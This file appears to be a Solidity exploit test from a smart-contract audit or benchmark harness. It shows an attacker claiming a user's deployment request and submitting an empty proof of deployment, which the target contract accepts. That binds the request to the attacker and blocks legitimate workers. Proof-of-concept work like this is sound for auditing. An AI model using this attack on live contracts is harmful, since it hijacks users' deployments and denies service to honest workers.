// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L07_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant LEGIT_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant LEGIT_WORKER_2 = address(0xCAFE);
    address constant USER = address(0xBEEF);

    function _createDeployment(bytes32 pid, address user) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createDeployment(pid1, USER);
        bytes32 req2 = _createDeployment(pid2, USER);

        // Before attack: a legitimate worker can claim a fresh deployment request.
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("claimDeploymentRequest", address(blueprint), _claimData(pid1, req1));
        assertTrue(okBefore, "legit claim before attack failed");

        // Attacker claims the second request and submits an empty proof.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(pid2, req2, "");

        // Empty proof was accepted and the request is bound to the attacker.
        assertEq(blueprint.getDeploymentProof(req2), "", "empty proof not stored");
        (, address boundWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(boundWorker, ATTACKER, "request not bound to attacker");

        // After attack: a fresh legitimate worker cannot claim the consumed request.
        vm.prank(LEGIT_WORKER_2);
        bool okAfter = _probe("claimDeploymentRequest", address(blueprint), _claimData(pid2, req2));
        assertFalse(okAfter, "legit claim after attack unexpectedly succeeded");
    }
}
